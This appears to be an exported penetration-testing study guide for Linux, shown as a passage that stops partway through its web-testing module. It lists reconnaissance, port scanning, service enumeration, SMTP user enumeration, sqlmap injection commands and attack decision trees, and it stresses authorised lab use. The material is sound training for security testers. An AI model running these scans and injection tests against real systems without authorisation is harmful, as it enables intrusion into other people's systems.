<!-- Synced from Notion: ALL_IN_ONE_LINUX. Exported 2026-12-06. -->

# ALL_IN_ONE_LINUX — Linux Penetration Testing Study Hub

> **Export note:** This file mirrors the Linux-only Notion curriculum. Expand a module or a topic to study it. Use the linked decision workflow to choose the next assessment step. All testing must remain within written authorisation and scope.

## Curriculum navigation

- [01 — Reconnaissance & OSINT](#linux-module-01-reconnaissance-and-osint)
- [02 — Scanning & Service Enumeration](#linux-module-02-scanning-and-service-enumeration)
- [03 — Web Application Testing](#linux-module-03-web-application-testing)
- [04 — Exploitation & Initial Access](#linux-module-04-exploitation-and-initial-access)
- [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets)
- [06 — Linux Privilege Escalation](#linux-module-06-privilege-escalation)
- [09 — Linux Post-Exploitation & Internal Enumeration](#linux-module-09-post-exploitation-and-internal-enumeration)
- [10 — Linux Pivoting & Tunneling](#linux-module-10-pivoting-and-tunneling)
- [11 — Linux Automation & Tooling](#linux-module-11-automation-and-tooling)
- [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

---

**Scope:** Linux-focused reconnaissance, service enumeration, web assessment, initial access, Linux credentials, privilege escalation, post-exploitation, pivoting and reporting. Windows privilege escalation and Active Directory are excluded from the Linux learning path.

### Linux learning path

**01 Recon → 02 Scanning → 03 Web Testing → 04 Initial Access → 05 Linux Credentials → 06 Linux PrivEsc → 09 Linux Post-Exploitation → 10 Linux Pivoting → 11 Linux Automation → 12 Linux Workflow**

---

## Where should I go?

| If you want to... | Open |
| --- | --- |
| Start with target discovery | 01 — Reconnaissance & OSINT |
| Identify ports and services | 02 — Scanning & Service Enumeration |
| Assess HTTP/HTTPS applications | 03 — Web Application Testing |
| Validate a possible entry point | 04 — Exploitation & Initial Access |
| Review Linux credentials, keys and secrets | 05 — Linux Credential Attacks & Secrets |
| Escalate a Linux shell | 06 — Linux Privilege Escalation |
| Enumerate a compromised Linux host | 09 — Linux Post-Exploitation |
| Reach an in-scope internal service | 10 — Linux Pivoting & Tunneling |
| Automate repeatable Linux checks | 11 — Linux Automation & Tooling |
| Follow the complete decision tree | 12 — Linux Assessment Workflow |

## Study modules

### Phase 1 — Discover and enumerate

[01 — Reconnaissance & OSINT](#curriculum)

[02 — Scanning & Service Enumeration](#curriculum)

### Phase 2 — Assess exposed applications

[03 — Web Application Testing](#curriculum)

### Phase 3 — Initial access and credentials

[04 — Exploitation & Initial Access](#curriculum)

[05 — Linux Credential Attacks & Secrets](#curriculum)

### Phase 4 — Linux privilege escalation

[06 — Linux Privilege Escalation](#curriculum)

### Phase 5 — Linux post-exploitation and internal access

[09 — Linux Post-Exploitation & Internal Enumeration](#curriculum)

[10 — Linux Pivoting & Tunneling](#curriculum)

### Phase 6 — Automation and integrated workflow

[11 — Linux Automation & Tooling](#curriculum)

[12 — Linux Assessment Workflow](#curriculum)

## Linux workflow rule

**Discover → Enumerate → Validate → Gain access → Identify Linux → Escalate → Re-enumerate → Pivot if justified → Verify → Report**

Every new shell, privilege level or reachable host starts a fresh enumeration cycle. Follow the linked IF/ELSE decision tree in Module 12 rather than running commands randomly.

## IF / ELSE structural decision workflow

Use this as the working order during an assessment. Each **IF** is a decision gate; each **ELSE** tells you what to verify next. Do not skip ahead without evidence.

```txt
IF target is authorised and in scope?
  YES → identify hosts and enumerate ports/services
  NO  → STOP

IF a service is exposed?
  YES → follow that service's enumeration branch
  NO  → validate scan coverage, routes and filtering

IF a weakness or valid access path is confirmed?
  YES → validate impact, then attempt the scoped initial-access path
  NO  → return to focused enumeration; do not guess

IF a shell is obtained?
  YES → identify OS, user, groups, kernel and network
  NO  → continue service-specific assessment

IF the host is Linux?
  YES → follow Linux privilege-escalation checks in priority order
  NO  → switch to the correct OS notes

IF privileges change?
  YES → re-enumerate the host and compare new access
  NO  → record findings and test the next evidence-led branch

IF an in-scope internal service requires access through this host?
  YES → select and verify an approved pivot/tunnel
  NO  → do not create a tunnel

IF a tool reports a possible weakness?
  YES → manually validate prerequisites and impact
  NO  → continue with the next relevant check

IF the objective is met, scope ends, or no new evidence emerges?
  YES → stop, preserve evidence and report
  NO  → return to the relevant decision gate
```

**Full linked workflow:** [12 — Linux Assessment Workflow](#curriculum)

## Scope and safety

Use these notes only on systems and networks you own or are explicitly authorised to assess. This dashboard is the Linux-only study path; Windows and Active Directory study material remains in the separate Windows notes.

---

## Detailed modules

## Linux Module 01: Reconnaissance and OSINT

<details>
<summary>Expand module notes — 01 — Reconnaissance & OSINT</summary>

**Related concepts:** [02 — Scanning & Service Enumeration](#linux-module-02-scanning-and-service-enumeration) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

<details>
<summary>WHOIS</summary>

```bash
whois TARGET.COM
```

- `whois` → queries registration/ownership data for the domain.
- `TARGET.COM` → target domain.

</details>

<details>
<summary>DNS — Common Records</summary>

```bash
dig TARGET.COM A
dig TARGET.COM AAAA
dig TARGET.COM MX
dig TARGET.COM NS
dig TARGET.COM TXT
```

- `dig` → performs DNS queries.
- `A` → IPv4 address.
- `AAAA` → IPv6 address.
- `MX` → mail servers.
- `NS` → authoritative name servers.
- `TXT` → TXT records such as SPF/verification data.

</details>

<details>
<summary>DNS Zone Transfer</summary>

```bash
dig AXFR TARGET.COM @NS1.TARGET.COM
```

- `AXFR` → requests a full DNS zone transfer.
- **In plain words:** a zone transfer asks the DNS server to send the domain’s full list of DNS records (like a copy for another DNS server). If access is misconfigured, it can reveal hostnames; many servers correctly refuse the request.
- `@NS1.TARGET.COM` → sends the query to the specified DNS server.

</details>

<details>
<summary>Certificate Transparency</summary>

```bash
curl -s 'https://crt.sh/?q=%25.TARGET.COM&output=json' | jq -r '.[].name_value' | sort -u
```

- `curl` → requests the [crt.sh](http://crt.sh) result.
- `-s` → silent mode; hides progress output.
- `jq -r` → extracts certificate names as plain text.
- `sort -u` → sorts results and removes duplicates.

</details>

<details>
<summary>DNS Subdomain Enumeration</summary>

```bash
gobuster dns -d TARGET.COM -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

- `dns` → selects DNS enumeration mode.
- `-d` → target domain.
- `-w` → wordlist containing candidate subdomains.

</details>

<details>
<summary>Web Technology Fingerprinting</summary>

```bash
whatweb http://TARGET
```

- `whatweb` → identifies technologies exposed by the web server.
- `http://TARGET` → target URL.

</details>

<details>
<summary>HTTP Headers</summary>

```bash
curl -I http://TARGET
```

- `-I` → requests headers only instead of the full page body.

</details>

<details>
<summary>Search Engine Queries</summary>

```txt
site:target.com filetype:pdf
site:target.com inurl:admin
site:target.com intitle:"index of"
```

- `site:` → restricts results to the target domain.
- `filetype:` → searches for a specific file type.
- `inurl:` → searches for a word inside the URL.
- `intitle:` → searches for a word inside the page title.

</details>

<details>
<summary>Recon Output → Next Command</summary>

```txt
Domain → DNS → subdomains → IPs → live hosts → Nmap → service enumeration
```

**Rule:** once you have an IP/hostname, move to **02 — Scanning & Service Enumeration**.

</details>

# Practical Attack Paths

> **Use this section as the decision tree.** Each path is: method → command order → expected result → fallback.

<details>
<summary>1\. Target / Hostname Discovery</summary>

```bash
whois DOMAIN
host DOMAIN
nslookup DOMAIN
```

- `whois` → queries domain registration information.
- `host` → performs DNS lookups.
- `nslookup` → queries DNS records.

**Expected:** domain/IP/nameservers appear.

**If incomplete:** move to certificate and search-engine discovery.

</details>

<details>
<summary>2\. DNS Enumeration</summary>

```bash
dig DOMAIN A
 dig DOMAIN MX
 dig DOMAIN NS
```

- `A` → IPv4 address records.
- `MX` → mail-server records.
- `NS` → authoritative nameserver records.

**Expected:** additional infrastructure or mail hosts.

**If a DNS server looks authoritative:** test for zone transfer in the authorized lab.

```bash
dig axfr @DNS_SERVER DOMAIN
```

- `axfr` → requests an AXFR zone transfer.
- `@DNS_SERVER` → sends the query to the specified DNS server.

**If refused:** continue with passive subdomain discovery.

</details>

<details>
<summary>3\. Web Discovery</summary>

```bash
curl -I https://TARGET
whatweb https://TARGET
gobuster dir -u https://TARGET -w WORDLIST
```

- `-I` → headers only.
- `-u` → target URL.
- `-w` → wordlist.

**Expected:** server headers, technologies, directories.

**If the main site reveals little:** enumerate DNS names, virtual hosts and common files.

</details>

<details>
<summary>4\. Passive OSINT</summary>

```txt
Domain
→ certificate transparency
→ search-engine results
→ discovered hostnames
→ DNS resolution
→ reachable targets
```

**Fallback:** move to active scanning only after the passive list is exhausted.

</details>

# eCPPT Coverage Upgrade — Recon Playbooks

<details>
<summary>DNS → Hosts → Services</summary>

```txt
DOMAIN
→ A / AAAA / CNAME / MX / NS / TXT
→ subdomains
→ resolve names to IPs
→ identify unique hosts
→ scan each host
```

</details>

<details>
<summary>Virtual Host Discovery</summary>

```bash
ffuf -u http://TARGET -H 'Host: FUZZ.DOMAIN' -w WORDLIST -fs SIZE
```

- `-u` → target URL.
- `-H` → adds a custom HTTP header.
- `FUZZ` → replacement point for candidate hostnames.
- `-w` → wordlist.
- `-fs` → filters responses by body size.

Expected: a response different from the normal/default virtual host.

If nothing changes: verify DNS/Host-header behavior, try a different wordlist, then move on.

</details>

<details>
<summary>DNS Service Follow-up</summary>

```txt
53/tcp or 53/udp
→ identify DNS server
→ enumerate records
→ test authorized AXFR
→ identify names
→ resolve names
→ add discovered hosts to scan list
```

</details>

<details>
<summary>NFS Follow-up</summary>

```bash
showmount -e TARGET
```

- `-e` → lists exported NFS shares.

If exports appear: inspect only authorized lab shares and look for configuration/credential material.

</details>

<details>
<summary>Recon Stop Condition</summary>

Stop passive recon when additional results stop producing new hosts, names, credentials, or attack surface. Move to active enumeration instead of collecting the same information repeatedly.

</details>

<details>
<summary>Tool Notes — Recon</summary>

**Tool: Gobuster (DNS mode)**  
**Information:** Finds candidate subdomains that resolve in the target DNS zone.  
**Comment:** Run after collecting the base domain and a DNS wordlist; verify each hostname and resolve it before adding it to the target list.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y gobuster
command -v gobuster
```

The final command should print the installed path.

**Tool: WhatWeb**  
**Information:** Reports likely web technologies, server headers, and framework clues.  
**Comment:** Run against each authorized web URL before choosing targeted web checks. Treat fingerprints as leads and confirm them manually.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y whatweb
command -v whatweb
```

**Tool: FFUF (virtual-host mode)**  
**Information:** Finds hostnames that produce responses different from the default virtual host.  
**Comment:** Run when DNS or certificate results suggest hidden hostnames; compare status/size with the baseline before accepting a result.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y ffuf
command -v ffuf
```

</details>

<details>
<summary>Quick Explanations</summary>

- **DNS zone transfer (AXFR):** A legitimate DNS replication request that asks a DNS server for the domain’s full record list. If a server mistakenly allows anyone to request it, the records can reveal hostnames. The command asks the named server; “refused” is a normal result.
- **Certificate transparency:** Public append-only logs of TLS certificates. Searching them can reveal hostnames that were included in certificates, even if those hosts are not linked from the main website.
- **Virtual host:** One web server can host several sites at the same IP. The HTTP `Host` header tells it which site to show; changing that header can reveal hidden lab hostnames.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **whois** — Looks up public domain registration details such as registrar and nameservers. Use it at the start of passive recon.
- **dig / host / nslookup** — Ask DNS for records such as IP addresses and mail servers. Use them to connect a domain name to hosts and services.
- **curl** — Sends an HTTP request and prints the server’s response. Use `-I` to inspect headers without downloading the page.
- **jq** — Selects fields from JSON output; here it extracts certificate hostnames. **sort -u** sorts those names and removes duplicates.
- **Gobuster (DNS)** — Tries candidate subdomain names from a wordlist and reports ones that resolve. Use it after you have the base domain and a suitable list.
- **WhatWeb** — Guesses which web server, framework, or content system a site uses. Use the result as a clue for what to inspect next.
- **FFUF (Host header)** — Tries candidate hostnames in the HTTP Host header. Use it when several sites may share one IP.
- **showmount** — Asks an NFS server which shared folders it exports. Use it when Nmap finds NFS, then inspect only shares allowed by the lab.

</details>

</details>

## Linux Module 02: Scanning and Service Enumeration

<details>
<summary>Expand module notes — 02 — Scanning & Service Enumeration</summary>

**Related concepts:** [01 — Reconnaissance & OSINT](#linux-module-01-reconnaissance-and-osint) · [03 — Web Application Testing](#linux-module-03-web-application-testing) · [04 — Exploitation & Initial Access](#linux-module-04-exploitation-and-initial-access) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** command first. Explanation = flags only.

<details>
<summary>Fast Nmap Scan</summary>

```bash
nmap -sC -sV TARGET
```

- `-sC` → runs Nmap's default NSE script set.
- `-sV` → detects service/application versions.
- `TARGET` → IP or hostname being scanned.

</details>

<details>
<summary>OS + Version + Default Scripts</summary>

```bash
sudo nmap -O -sV -sC TARGET
```

- `sudo` → runs Nmap with elevated privileges when required.
- `-O` → attempts operating-system detection.
- `-sV` → detects service versions.
- `-sC` → runs default NSE scripts.

</details>

<details>
<summary>Full TCP Port Scan</summary>

```bash
nmap -p- --min-rate 1000 -T4 TARGET -oN nmap-full.txt
```

- `-p-` → scans TCP ports 1–65535.
- `--min-rate 1000` → requests at least 1000 packets/second.
- `-T4` → uses a faster timing template.
- `-oN` → saves output in normal Nmap format.

</details>

<details>
<summary>Scan Only Discovered Ports</summary>

```bash
nmap -sC -sV -p 22,80,443,445 TARGET -oN nmap-targeted.txt
```

- `-p` → limits the scan to the listed ports.
- `-oN` → saves the results to a readable text file.

</details>

<details>
<summary>UDP Scan</summary>

```bash
sudo nmap -sU --top-ports 100 TARGET -oN nmap-udp.txt
```

- `-sU` → scans UDP ports.
- `--top-ports 100` → scans Nmap's 100 most common UDP ports.
- `-oN` → saves normal output.

</details>

<details>
<summary>HTTP</summary>

```bash
curl -I http://TARGET
whatweb http://TARGET
nikto -h http://TARGET
```

- `curl -I` → displays HTTP response headers.
- `whatweb` → fingerprints web technologies.
- `nikto -h` → scans the specified web host for common server/web issues.

</details>

<details>
<summary>Directory Discovery — Gobuster</summary>

```bash
gobuster dir -u http://TARGET -w /usr/share/wordlists/dirb/common.txt
```

- `dir` → selects directory/file enumeration mode.
- `-u` → target URL.
- `-w` → wordlist.

</details>

<details>
<summary>Directory Discovery — FFUF</summary>

```bash
ffuf -u http://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```

- `-u` → target URL; `FUZZ` is replaced by each wordlist entry.
- `-w` → wordlist.
- `-fc 404` → filters out HTTP 404 responses.

</details>

<details>
<summary>Directory Discovery — Feroxbuster</summary>

```bash
feroxbuster -u http://TARGET -w /usr/share/wordlists/dirb/common.txt
```

- `-u` → target URL.
- `-w` → wordlist.

</details>

<details>
<summary>FTP</summary>

```bash
nmap -p21 -sC -sV TARGET
ftp TARGET
```

- `-p21` → scans FTP port 21.
- `ftp TARGET` → starts an FTP client connection.

</details>

<details>
<summary>SMB</summary>

```bash
nmap -p445 --script smb-enum-shares,smb-os-discovery TARGET
smbclient -L //TARGET/ -N
```

- `-p445` → scans TCP 445.
- `--script` → selects the specified NSE scripts.
- `smb-enum-shares` → enumerates SMB shares.
- `smb-os-discovery` → attempts SMB-based OS/domain discovery.
- `-L` → lists available SMB shares.
- `-N` → attempts access without a password.

</details>

<details>
<summary>SSH</summary>

```bash
nmap -p22 -sV --script ssh2-enum-algos TARGET
```

- `-p22` → scans SSH port 22.
- `-sV` → detects the SSH version.
- `--script ssh2-enum-algos` → enumerates supported SSH algorithms.

</details>

<details>
<summary>DNS</summary>

```bash
nmap -p53 --script dns-recursion,dns-service-discovery TARGET
```

- `-p53` → scans DNS port 53.
- `dns-recursion` → checks DNS recursion behavior.
- `dns-service-discovery` → gathers DNS service information.

</details>

<details>
<summary>SMTP</summary>

```bash
nmap -p25,465,587 -sV --script smtp-commands TARGET
```

- `-p25,465,587` → scans common SMTP ports.
- `-sV` → detects SMTP versions.
- `smtp-commands` → enumerates supported SMTP commands.

</details>

<details>
<summary>SNMP</summary>

```bash
sudo nmap -sU -p161 --script snmp-info TARGET
```

- `-sU` → UDP scan mode.
- `-p161` → scans the standard SNMP port.
- `snmp-info` → attempts to retrieve SNMP system information.

</details>

<details>
<summary>Save Everything</summary>

```bash
nmap -sC -sV TARGET -oA target-scan
```

- `-oA` → saves normal, XML, and grepable output using the supplied base filename.

**Next:** move from discovered ports to the matching service module in **03 — Web Application Testing** or the relevant protocol notes.

</details>

# Practical Enumeration Paths

> **Decision rule:** identify the open service → run the matching enumeration sequence → interpret output → move to the next branch if nothing useful appears.

<details>
<summary></summary>

1. TCP Ports

```bash
nmap -p- TARGET -oA nmap/full
nmap -O -sV -sC -p PORTS TARGET -oA nmap/targeted
```

- `-p-` → scans all TCP ports.
- `-O` → OS detection.
- `-sV` → service/version detection.
- `-sC` → default NSE scripts.
- `-oA` → saves multiple output formats.

**Expected:** open ports + service/version information.

**If version is unclear:** run a targeted `-sV` scan on that port.

</details>

<details>
<summary></summary>

2. UDP

```bash
sudo nmap -sU --top-ports 100 TARGET
```

- `-sU` → UDP scan.
- `--top-ports 100` → scans the 100 most common UDP ports.

**Expected:** open/open\|filtered UDP services.

**If interesting UDP service appears:** enumerate that protocol specifically.

</details>

<details>
<summary></summary>

3. HTTP

```bash
curl -I http://TARGET
whatweb http://TARGET
gobuster dir -u http://TARGET -w WORDLIST
ffuf -u http://TARGET/FUZZ -w WORDLIST -fc 404
```

- `-I` → headers only.
- `-u` → target URL.
- `-w` → wordlist.
- `-fc 404` → filters HTTP 404 responses.

**Expected:** technology, directories, files, status codes.

**If directory discovery is weak:** change wordlist/extensions or move to parameter/vhost discovery.

</details>

<details>
<summary></summary>

4. SMB

```bash
nmap -p445 --script smb-enum-shares,smb-os-discovery TARGET
smbclient -L //TARGET/ -N
```

- `-p445` → SMB port.
- `--script` → selected NSE scripts.
- `-L` → lists SMB shares.
- `-N` → attempts without a password.

**Expected:** shares, OS information, accessible resources.

**If anonymous access fails:** test authorized credentials.

</details>

<details>
<summary></summary>

5. FTP / SSH / SMTP / SNMP

```txt
FTP → banner → anonymous login → files
SSH → version → authentication methods → credentials
SMTP → banner → supported commands → usernames
SNMP → community string → system/network information
```

**Expected:** service-specific information or credentials.

**If one branch gives nothing:** continue with the next open service instead of repeatedly attacking the same port.

</details>

# eCPPT Coverage Upgrade — Service Playbooks

<details>
<summary>NFS</summary>

```bash
showmount -e TARGET
nmap -p111,2049 -sV TARGET
```

- `-e` → lists NFS exports.
- `-p111,2049` → scans common RPC/NFS ports.
- `-sV` → detects service versions.

Path: exports → access → files/configuration → credentials → next service.

</details>

<details>
<summary>SNMP</summary>

```bash
sudo nmap -sU -p161 --script snmp-info TARGET
```

- `-sU` → UDP scan.
- `-p161` → SNMP port.
- `--script snmp-info` → requests SNMP system information.

If SNMP is exposed: identify version/community behavior, enumerate useful system/network information, then feed discovered names/IPs back into reconnaissance.

</details>

<details>
<summary>SMTP Username Enumeration</summary>

```bash
nmap -p25,465,587 --script smtp-enum-users TARGET
```

- `-p25,465,587` → common SMTP ports.
- `--script smtp-enum-users` → attempts username enumeration through SMTP behavior.

If valid usernames are found: move to Initial Access rather than repeatedly enumerating SMTP.

</details>

<details>
<summary>SMB Extended Path</summary>

```bash
nmap -p445 --script smb-protocols,smb-security-mode,smb-enum-shares TARGET
```

- `--script` → selects NSE scripts.
- `smb-protocols` → identifies supported SMB dialects.
- `smb-security-mode` → checks SMB security configuration.
- `smb-enum-shares` → enumerates shares.

Then: anonymous access → authenticated access → interesting files → credentials → lateral movement.

</details>

<details>
<summary>FTP Path</summary>

```txt
21/tcp
→ banner/version
→ anonymous login
→ readable files
→ writable location
→ credentials/configuration
→ search version-specific vulnerability
```

</details>

<details>
<summary>Database Ports</summary>

```txt
3306 MySQL
1433 MSSQL
5432 PostgreSQL
6379 Redis
27017 MongoDB
```

For every discovered database:

```txt
identify version
→ test authorized/default access
→ enumerate databases/data
→ search for credentials/secrets
→ check whether recovered credentials work elsewhere
```

</details>

<details>
<summary>Service Enumeration Rule</summary>

```txt
OPEN PORT
→ identify service
→ identify version
→ anonymous/default access?
→ authenticated enumeration?
→ misconfiguration?
→ credentials/secrets?
→ known vulnerability?
→ exploit only after validation
```

</details>

<details>
<summary>Tool Notes — Scanning & Service Enumeration</summary>

**Tool: Nmap**  
**Information:** Lists reachable ports and can identify service versions, operating-system clues, and script findings.  
**Comment:** Start with a broad authorized lab scan, then scan discovered ports with service/version detection. Save output with `-oA` so you can revisit it.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y nmap
command -v nmap
```

**Tool: Gobuster / FFUF / Feroxbuster**  
**Information:** Finds candidate web paths; results include response status and other response-size clues.  
**Comment:** Use against an in-scope web service after recording a baseline response. Inspect promising paths manually; filter only known baseline noise.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y gobuster ffuf feroxbuster
command -v gobuster ffuf feroxbuster
```

**Tool: Netcat (nc)**  
**Information:** Shows whether a TCP connection can be made to a specified host and port; can also provide a simple lab listener.  
**Comment:** Use for a narrow connectivity check or to receive a lab callback when the exercise calls for it.  
**Install if missing in Kali:**

```bash
sudo apt update
sudo apt install -y netcat-openbsd
command -v nc
```

**Tool: Nmap service scripts**  
**Information:** Returns service-specific enumeration clues such as SMB shares, SMTP commands, and SNMP system details.  
**Comment:** Select scripts that match an already identified service and target only the authorized host/port; confirm findings with the service’s native client.

</details>

<details>
<summary>Quick Explanations</summary>

- **Port scan:** Checks which numbered network services respond. An open port is a lead; it does not by itself prove a vulnerability.
- **Service/version detection:** Nmap sends small probes to guess the program and version behind a port. Use the result to choose the next enumeration step, then verify important version clues.
- **UDP scan:** Checks connectionless services such as DNS and SNMP. UDP often gives less certain results than TCP, so “open\|filtered” means Nmap could not tell which state applies.
- **Directory discovery:** Tries a wordlist of likely web paths and reports unusual responses. A result may be a real page or a generic error page; open it to confirm.

</details>

<details>
<summary>Tool Quick Guide</summary>

- **Nmap** — Checks ports and probes services to identify what is listening. Use broad scans for discovery, then targeted scans for version and service details.
- **RustScan** — Quickly checks many TCP ports and can pass open ports to Nmap. Use it for discovery; rely on Nmap to identify services.
- **Gobuster / FFUF / Feroxbuster** — Try likely web paths from a wordlist and show response clues. Use them after confirming a web service; manually open interesting results.
- **ftp / smbclient** — Connect to FTP or SMB services so you can inspect available files or shares. Use only after the matching service is found.
- **smbclient** — Connects to SMB/Samba shares exposed by a Linux host or another in-scope system. Use it after Nmap identifies TCP/445; enumerate only shares and files permitted by the lab.
- **Nmap NSE scripts** — Add small service-specific checks to Nmap, for example SMB share or SMTP command discovery. Choose scripts that match the service and confirm results with its client.
- **showmount** — Lists NFS shares offered by a server. Use it when NFS is detected and follow the lab’s share permissions.

</details>

</details>

## Linux Module 03: Web Application Testing

<details>
<summary>Expand module notes — 03 — Web Application Testing</summary>

**Related concepts:** [02 — Scanning & Service Enumeration](#linux-module-02-scanning-and-service-enumeration) · [04 — Exploitation & Initial Access](#linux-module-04-exploitation-and-initial-access) · [05 — Linux Credential Attacks & Secrets](#linux-module-05-credential-attacks-and-secrets) · [12 — Linux Assessment Workflow](#linux-module-12-assessment-workflow)

> **Format:** practical commands and request patterns. Explanation = flags/options only.

<details>
<summary>Headers</summary>

```bash
curl -I https://TARGET
```

- `-I` → requests response headers only.

```bash
curl -i https://TARGET
```

- `-i` → includes response headers with the response body.

</details>

<details>
<summary>HTTP Methods</summary>

```bash
curl -i -X OPTIONS https://TARGET
```

- `-i` → shows headers and body.
- `-X OPTIONS` → sends an HTTP OPTIONS request.

</details>

<details>
<summary>Follow Redirects</summary>

```bash
curl -i -L http://TARGET
```

- `-L` → follows HTTP redirects.

</details>

<details>
<summary>Robots / Sitemap</summary>

```bash
curl -i https://TARGET/robots.txt
curl -i https://TARGET/sitemap.xml
```

- `-i` → displays response headers as well as content.

</details>

<details>
<summary>Technology Fingerprinting</summary>

```bash
whatweb https://TARGET
```

- `whatweb` → identifies technologies from the target response.

</details>

<details>
<summary>Directory / File Discovery</summary>

```bash
gobuster dir -u https://TARGET -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip
```

- `dir` → directory/file enumeration mode.
- `-u` → target URL.
- `-w` → wordlist.
- `-x` → appends the supplied file extensions to wordlist entries.

```bash
ffuf -u https://TARGET/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404
```

- `-u` → target URL with `FUZZ` as the replacement point.
- `-w` → wordlist.
- `-fc 404` → filters HTTP 404 responses.

</details>

<details>
<summary>Request with Parameters</summary>

```bash
curl -i 'https://TARGET/page?id=1'
```

- `-i` → displays headers plus body.
- `?id=1` → supplies the `id` parameter with value `1`.

</details>

<details>
<summary>POST Data</summary>

```bash
curl -i -X POST -d 'username=test&password=test' https://TARGET/login
```

- `-X POST` → sends a POST request.
- `-d` → sends form/body data.

</details>

<details>
<summary>Cookies</summary>

```bash
curl -i -b 'session=VALUE' https://TARGET/account
```

- `-b` → sends the supplied cookie with the request.

</details>

<details>
<summary>Save Cookies</summary>

```bash
curl -c cookies.txt -i https://TARGET/login
```

- `-c` → writes received cookies to a file.

</details>

<details>
<summary>Use Saved Cookies</summary>

```bash
curl -b cookies.txt -i https://TARGET/account
```

- `-b` → reads cookies from the specified file.

</details>

<details>
<summary>Basic Authentication</summary>

```bash
curl -u USER:PASSWORD https://TARGET
```

- `-u` → sends HTTP Basic Authentication credentials.

</details>

<details>
<summary>Custom Header</summary>

```bash
curl -i -H 'X-Forwarded-For: 127.0.0.1' https://TARGET
```

- `-H` → adds a custom HTTP header.

</details>

<details>
<summary>Web Fuzzing Parameters</summary>

```bash
ffuf -u 'https://TARGET/page?FUZZ=test' -w params.txt -fs 0
```

- `FUZZ` → replacement point.
- `-w` → parameter-name wordlist.
- `-fs 0` → filters responses with the specified response size.

</details>

<details>
<summary>SQL Injection — SQLMap Lab Use</summary>

```bash
sqlmap -u 'https://TARGET/item?id=1' --batch
```

- `-u` → target URL containing the parameter to test.
- `--batch` → automatically chooses default answers instead of asking interactively.

</details>

<details>
<summary>SQLMap with a Saved Request</summary>

```bash
sqlmap -r request.txt --batch
```

- `-r` → reads the HTTP request from a file.
- `--batch` → uses automatic default answers.

</details>

<details>
<summary>Burp / ZAP Workflow</summary>

```txt
Browser → Burp/ZAP → capture request → send to Repeater/manual request tool → modify one value → compare response
```

</details>

<details>
<summary>Useful Browser Checks</summary>

```txt
DevTools → Network → request/response
DevTools → Application → Cookies / Local Storage / Session Storage
DevTools → Sources → JavaScript
```

</details>

<details>
<summary>Quick Web Workflow</summary>

```txt
curl -I
→ whatweb
→ robots.txt / sitemap.xml
→ gobuster / ffuf
→ inspect parameters
→ inspect authentication
→ test authorization
→ test input points
→ validate finding manually
```

</details>

# Practical Test Paths

> **Use the commands already listed above as the execution reference.** The goal here is to choose the next method instead of reading theory.

<details>
<summary>Web Attack Order</summary>

```txt
1. Discover pages / endpoints
2. Identify parameters
3. Capture a normal request
4. Change ONE input
5. Compare response
6. Validate the behavior
7. If not reproducible → stop that branch
8. Move to the next input or vulnerability category
```

</details>

<details>
<summary>Authentication Path</summary>

```txt
Login page
→ normal login request
→ inspect response/cookies/tokens
→ test alternate authentication behavior
→ if no weakness → session testing
```

**Expected:** a meaningful difference in status, redirect, cookie, token or response body.

</details>

<details>
<summary>Authorization Path</summary>

```txt
Authenticated request
→ identify object/function identifier
→ replay with an authorized test account
→ compare access to another permitted test object
→ if access is correctly enforced → move to another function
```

**Expected:** an authorization difference that can be reproduced.

</details>

<details>
<summary>Input / Injection Path</summary>

```txt
Find input
→ baseline request
→ change one value
→ compare response
→ validate
→ if no signal → try the next input location
→ if still no signal → move to another vulnerability category
```

**Expected:** a consistent response or application behavior change.

</details>

<details>
<summary>API Path</summary>

```txt
Find endpoint
→ identify method
→ identify parameters
→ replay request
→ change one parameter
→ compare response
→ validate access/control
```

**If one branch produces nothing useful:** record it as checked and continue. Do not spend the entire lab repeatedly testing the same input.

</details>

# eCPPT Coverage Upgrade — Web Vulnerability Playbooks

> Test only authorized applications. Start with a normal request, change one thing, compare the response, then validate manually.

<details>
<summary>SQL Injection</summary>

```txt
parameter
→ baseline request
→ single quote / harmless input variation
→ response/error difference
→ identify DB behavior
→ manual validation
→ use automation only after the parameter is confirmed interesting
→ extract only required lab evidence
```

If no signal: test another parameter/location. Do not assume the application is safe after one failed input.

</details>

<details>
<summary>XSS</summary>

```txt
input
→ reflected in response?
→ context: HTML / attribute / script / DOM
→ harmless proof-of-execution in lab
→ identify affected page/user context
```

Cover reflected and stored XSS; use browser DevTools/Burp to understand the exact sink/context.

</details>

<details>
<summary>Command Injection</summary>

```txt
input
→ baseline
→ harmless command-separator test in lab
→ response/timing difference
→ confirm command execution
→ determine execution user
→ document evidence
```

</details>

<details>
<summary>Path Traversal / LFI</summary>

```txt
file/path parameter
→ identify normalization behavior
→ test traversal variants in lab
→ confirm file disclosure
→ inspect application configuration
→ search for credentials/secrets
```

If file inclusion reaches an executable path, stop and reassess the exact execution chain before changing techniques.

</details>

<details>
<summary>File Upload → RCE Decision Path</summary>

```txt
upload feature
→ accepted extension/content type
→ upload location
→ server-side processing
→ can uploaded content execute?
→ verify with harmless lab proof
```

If execution is not possible: treat the upload as file storage/disclosure and move to another attack surface.

</details>

<details>
<summary>Authentication</summary>

```txt
login
→ normal request
→ username enumeration?
→ weak/default credentials?
→ password spraying where authorized?
→ brute force only when appropriate and within scope
→ session/token review
→ password reset review
```

</details>

<details>
<summary>Authorization / IDOR</summary>

```txt
Account A request
→ identify object/function identifier
→ replay with Account B or another authorized test object
→ compare response
→ confirm access-control difference
```

</details>

<details>
<summary>Session Testing</summary>

Check:

```txt
cookie flags
session rotation after login
logout invalidation
session fixation behavior
authorization tied to session/user
```

</details>

<details>
<summary>API Testing</summary>

```txt
discover endpoint
→ method
→ authentication
→ parameters/body
→ object identifiers
→ authorization
→ rate/error behavior
→ sensitive response data
```

</details>

<details>
<summary>Web Component Vulnerability</summary>

```txt
technology + exact version
→ identify component
